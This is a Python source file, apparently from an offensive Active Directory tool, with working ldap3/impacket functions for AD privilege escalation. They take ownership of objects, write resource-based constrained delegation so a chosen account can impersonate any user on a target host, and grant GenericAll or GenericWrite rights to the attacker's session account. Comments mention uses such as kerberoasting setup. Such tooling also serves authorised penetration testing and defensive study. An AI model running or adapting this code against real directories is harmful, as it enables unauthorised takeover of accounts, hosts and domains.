import time
import ssl
import os
from ldap3 import Server, ALL, Connection, NTLM, SUBTREE, Tls, MODIFY_ADD, MODIFY_REPLACE, SASL, KERBEROS
from impacket.ldap.ldaptypes import SR_SECURITY_DESCRIPTOR, LDAP_SID, ACE, ACCESS_ALLOWED_ACE, ACCESS_MASK
from rich import print
import readline
import rlcompleter
import atexit
import heapq
import shlex

# ADS right masks used by dacledit/BloodyAD/PowerView-style ACE grants (the
# standard "object generic mapping" for AD objects, [MS-ADTS]).
GENERIC_ALL_MASK = 0xF01FF      # 983551 -- full control
GENERIC_WRITE_MASK = 0x20028    # 131112 -- WriteProperty on all properties + self-write


def _escape_filter_chars(value):
    """Escape RFC 4515 special characters for safe LDAP filter embedding."""
    out = []
    for ch in str(value):
        if ch in "\\*()\x00":
            out.append("\\%02x" % ord(ch))
        else:
            out.append(ch)
    return "".join(out)


def _ensure_dacl(sd):
    """Return sd['Dacl'], creating an empty (but present) one first if the
    object currently has none. Without this, appending an ACE to a protected
    or DACL-less object crashes with AttributeError: 'NoneType' object has no
    attribute 'aces' -- the same class of crash as the unguarded-None bug in
    setpass, just one layer deeper (an empty/absent DACL instead of an
    absent password)."""
    from impacket.ldap.ldaptypes import ACL

    dacl = sd['Dacl'] if 'Dacl' in sd.fields else None
    if dacl is None:
        dacl = ACL()
        dacl['AclRevision'] = 2
        dacl['Sbz1'] = 0
        dacl['Sbz2'] = 0
        dacl.aces = []
        sd['Dacl'] = dacl
        sd['Control'] = sd['Control'] | 0x0004  # SE_DACL_PRESENT
    elif not hasattr(dacl, "aces") or dacl.aces is None:
        dacl.aces = []
    return dacl


def _has_matching_ace(dacl, sid_raw, mask):
    """True if dacl already grants at least `mask` to sid_raw via a plain
    ACCESS_ALLOWED_ACE. Used so re-running genericall/genericwrite/addrbcd
    against the same target doesn't keep stacking duplicate ACEs."""
    try:
        target_sid = LDAP_SID(sid_raw).formatCanonical()
    except Exception:
        return False
    for ace in getattr(dacl, "aces", None) or []:
        try:
            if ace['AceType'] != 0x00:  # ACCESS_ALLOWED_ACE_TYPE only
                continue
            ace_data = ace['Ace']
            ace_sid = ace_data['Sid'].formatCanonical()
            ace_mask = ace_data['Mask']['Mask']
            if ace_sid == target_sid and (ace_mask & mask) == mask:
                return True
        except Exception:
            continue
    return False


def cmd_setowner(conn, base_dn, target_user, sess_user):
    print(f"[*] Attempting to set owner of '{target_user}' to '{sess_user}'")

    esc_sess_user = _escape_filter_chars(sess_user)
    conn.search(base_dn, f"(sAMAccountName={esc_sess_user})", attributes=['objectSid'])
    if not conn.entries:
        print(f"[bold red][-] Could not resolve SID for current user {sess_user}[/bold red]")
        return
    owner_sid_raw = conn.entries[0]['objectSid'].raw_values[0]

    esc_target_user = _escape_filter_chars(target_user)
    conn.search(base_dn, f"(sAMAccountName={esc_target_user})", attributes=['distinguishedName'])
    if not conn.entries:
        print(f"[bold red][-] Could not resolve target user {target_user}[/bold red]")
        return
    target_dn = conn.entries[0].distinguishedName.value

    from ldap3.protocol.microsoft import security_descriptor_control
    ctrls = security_descriptor_control(sdflags=0x01)

    conn.search(target_dn, '(objectClass=*)', search_scope='BASE', attributes=['nTSecurityDescriptor'], controls=ctrls)

    if not conn.entries or 'nTSecurityDescriptor' not in conn.entries[0]:
        print(f"[bold red][-] Could not read nTSecurityDescriptor of target. You might lack permissions![/bold red]")
        return

    current_sd_raw = conn.entries[0]['nTSecurityDescriptor'].raw_values[0]

    from impacket.ldap.ldaptypes import SR_SECURITY_DESCRIPTOR, LDAP_SID
    sd = SR_SECURITY_DESCRIPTOR()
    sd.fromString(current_sd_raw)
    sd['OwnerSid'] = LDAP_SID(owner_sid_raw)
    new_sd_raw = sd.getData()
    
    changes = {'nTSecurityDescriptor': [(MODIFY_REPLACE, [new_sd_raw])]}
    
    conn.modify(target_dn, changes, controls=ctrls)

    if conn.result["result"] == 0:
        print(f"[bold green][+] Successfully took ownership of '{target_user}'[/bold green]")
    else:
        print(f"[bold red][-] Failed to change owner: {conn.result['description']}[/bold red]")
def cmd_addrbcd(conn, base_dn, target, service):
    """Add Resource-Based Constrained Delegation (RBCD) on 'target' for 'service'.

    After this, 'service' can impersonate any user on 'target' via S4U2Proxy.
    Requires WriteProperty/GenericWrite on target's msDS-AllowedToActOnBehalfOfOtherIdentity.
    """
    print(f"[*] Adding RBCD: {service} -> {target} (service can now impersonate users on {target} via S4U2Proxy)")

    # Resolve target DN (accept sAMAccountName, DN or SID)
    target_dn = None
    if target.startswith("CN="):
        target_dn = target
    elif target.startswith("S-1-"):
        conn.search(base_dn, f"(objectSid={_escape_filter_chars(target)})", attributes=["distinguishedName"])
        if not conn.entries:
            print(f"[bold red][-] Could not resolve target DN for SID {target}[/bold red]")
            return
        target_dn = str(conn.entries[0].distinguishedName)
    else:
        conn.search(base_dn, f"(sAMAccountName={_escape_filter_chars(target)})", attributes=["distinguishedName"])
        if not conn.entries:
            print(f"[bold red][-] Could not resolve target '{target}'[/bold red]")
            return
        target_dn = str(conn.entries[0].distinguishedName)

    # Resolve service's objectSid (accept sAMAccountName, DN or SID)
    service_sid = None
    if service.startswith("S-1-"):
        sid_obj = LDAP_SID()
        sid_obj.fromCanonical(service)
        service_sid = sid_obj.getData()
    else:
        conn_filter = (f"(distinguishedName={_escape_filter_chars(service)})" if service.startswith("CN=")
                       else f"(sAMAccountName={_escape_filter_chars(service)})")
        conn.search(base_dn, conn_filter, attributes=["objectSid", "distinguishedName"])
        if not conn.entries:
            print(f"[bold red][-] Could not resolve SID for service '{service}'[/bold red]")
            return
        service_sid = conn.entries[0].objectSid.raw_values[0]

    # Read target's msDS-AllowedToActOnBehalfOfOtherIdentity security descriptor
    from ldap3.protocol.microsoft import security_descriptor_control
    ctrls = security_descriptor_control(sdflags=0x04)

    conn.search(target_dn, '(objectClass=*)', search_scope='BASE',
                attributes=['msDS-AllowedToActOnBehalfOfOtherIdentity'], controls=ctrls)

    if not conn.entries or 'msDS-AllowedToActOnBehalfOfOtherIdentity' not in conn.entries[0]:
        print(f"[bold yellow][!] msDS-AllowedToActOnBehalfOfOtherIdentity not set on target. Creating new SD...[/bold yellow]")
        current_sd_raw = None
    else:
        raw_vals = conn.entries[0]['msDS-AllowedToActOnBehalfOfOtherIdentity'].raw_values
        current_sd_raw = raw_vals[0] if raw_vals else None

    from impacket.ldap.ldaptypes import SR_SECURITY_DESCRIPTOR, LDAP_SID, ACE, ACCESS_ALLOWED_ACE, ACCESS_MASK, ACL
    sd = SR_SECURITY_DESCRIPTOR()
    fresh = False
    if current_sd_raw:
        sd.fromString(current_sd_raw)
    else:
        fresh = True
        # Build a fresh SD with just our ACE in the DACL
        sd['Revision'] = b'\x01'
        sd['Sbz1'] = b'\x00'
        sd['Control'] = 0x0004  # SE_DACL_PRESENT
        # Create ACE
        nace = ACE()
        nace['AceType'] = 0x00
        nace['AceFlags'] = 0x00
        acedata = ACCESS_ALLOWED_ACE()
        acedata['Mask'] = ACCESS_MASK()
        acedata['Mask']['Mask'] = 0x00010000
        acedata['Sid'] = LDAP_SID(service_sid)
        nace['Ace'] = acedata

        # Build DACL ACL object
        acl = ACL()
        acl['AclRevision'] = 2
        acl['Sbz1'] = 0
        acl['Sbz2'] = 0
        acl.aces = [nace]
        sd['Dacl'] = acl

        # Null owner/group SIDs
        null_sid = LDAP_SID()
        null_sid.fromCanonical('S-1-0-0')
        sd['Sacl'] = b''
        sd['OwnerSid'] = null_sid
        sd['GroupSid'] = null_sid

    if not fresh:
        dacl = _ensure_dacl(sd)  # guards against a protected/DACL-less SD, not just a missing-attribute one
        if _has_matching_ace(dacl, service_sid, 0x00010000):
            print(f"[yellow][!] {service} already has RBCD rights on {target}; nothing to add.[/yellow]")
            return
        # ACE granting ADS_RIGHT_DS_CONTROL_ACCESS (0x00010000) to service SID
        nace = ACE()
        nace['AceType'] = 0x00  # ACCESS_ALLOWED_ACE_TYPE
        nace['AceFlags'] = 0x00

        acedata = ACCESS_ALLOWED_ACE()
        acedata['Mask'] = ACCESS_MASK()
        acedata['Mask']['Mask'] = 0x00010000  # ADS_RIGHT_DS_CONTROL_ACCESS
        acedata['Sid'] = LDAP_SID(service_sid)

        nace['Ace'] = acedata
        dacl.aces.append(nace)
    new_sd_raw = sd.getData()

    # Use MODIFY_ADD if attribute doesn't exist yet, MODIFY_REPLACE otherwise
    mod_op = MODIFY_ADD if fresh else MODIFY_REPLACE
    changes = {'msDS-AllowedToActOnBehalfOfOtherIdentity': [(mod_op, [new_sd_raw])]}

    # Write without SD control - the attribute value IS the raw SD
    conn.modify(target_dn, changes)

    if conn.result["result"] == 0:
        print(f"[bold green][+] RBCD set: {service} can now impersonate users on {target} via S4U2Proxy[/bold green]")
    else:
        print(f"[bold red][-] Failed to set RBCD: {conn.result['description']}[/bold red]")


def _grant_access(conn, base_dn, target_user, sess_user, mask, label):
    """Shared implementation behind cmd_genericall / cmd_genericwrite: grant
    `mask` on `target_user`'s nTSecurityDescriptor to `sess_user`'s SID."""
    print(f"[*] Attempting to grant {label} on '{target_user}' to '{sess_user}'")

    esc_sess_user = _escape_filter_chars(sess_user)
    conn.search(base_dn, f"(sAMAccountName={esc_sess_user})", attributes=['objectSid'])
    if not conn.entries:
        print(f"[bold red][-] Could not resolve SID for current user {sess_user}[/bold red]")
        return
    session_sid_raw = conn.entries[0]['objectSid'].raw_values[0]

    esc_target_user = _escape_filter_chars(target_user)
    conn.search(base_dn, f"(sAMAccountName={esc_target_user})", attributes=['distinguishedName'])
    if not conn.entries:
        print(f"[bold red][-] Could not resolve target user {target_user}[/bold red]")
        return
    target_dn = conn.entries[0].distinguishedName.value

    from ldap3.protocol.microsoft import security_descriptor_control
    ctrls = security_descriptor_control(sdflags=0x04)

    conn.search(target_dn, '(objectClass=*)', search_scope='BASE', attributes=['nTSecurityDescriptor'], controls=ctrls)

    if not conn.entries or 'nTSecurityDescriptor' not in conn.entries[0]:
        print(f"[bold red][-] Could not read nTSecurityDescriptor of target. You might lack permissions! [/bold red]")
        return

    current_sd_raw = conn.entries[0]['nTSecurityDescriptor'].raw_values[0]

    sd = SR_SECURITY_DESCRIPTOR()
    sd.fromString(current_sd_raw)

    dacl = _ensure_dacl(sd)
    if _has_matching_ace(dacl, session_sid_raw, mask):
        print(f"[yellow][!] {sess_user} already has {label} on {target_user}; nothing to add.[/yellow]")
        return

    nace = ACE()
    nace['AceType'] = 0x00
    nace['AceFlags'] = 0x00

    acedata = ACCESS_ALLOWED_ACE()
    acedata['Mask'] = ACCESS_MASK()
    acedata['Mask']['Mask'] = mask
    acedata['Sid'] = LDAP_SID(session_sid_raw)

    nace['Ace'] = acedata

    dacl.aces.append(nace)
    new_sd_raw = sd.getData()

    changes = {'nTSecurityDescriptor': [(MODIFY_REPLACE, [new_sd_raw])]}

    conn.modify(target_dn, changes, controls=ctrls)

    if conn.result["result"] == 0:
        print(f"[bold green][+] Successfully granted {label} on '{target_user}' to '{sess_user}'[/bold green]")
    else:
        print(f"[bold red][-] Failed to grant {label}: {conn.result['description']}[/bold red]")


def cmd_genericall(conn, base_dn, target_user, sess_user):
    _grant_access(conn, base_dn, target_user, sess_user, GENERIC_ALL_MASK, "GenericAll")


def cmd_genericwrite(conn, base_dn, target_user, sess_user):
    """Grant GenericWrite (WriteProperty on all properties) on target_user to
    sess_user. Enough to, e.g., set servicePrincipalName (kerberoasting setup),
    msDS-AllowedToDelegateTo (constrained delegation), or logonHours -- but
    unlike GenericAll, NOT enough to change the target's password, take
    ownership, or edit the DACL itself (no WRITE_DAC/WRITE_OWNER/User-Force-
    Change-Password bit in this mask)."""
    _grant_access(conn, base_dn, target_user, sess_user, GENERIC_WRITE_MASK, "GenericWrite")

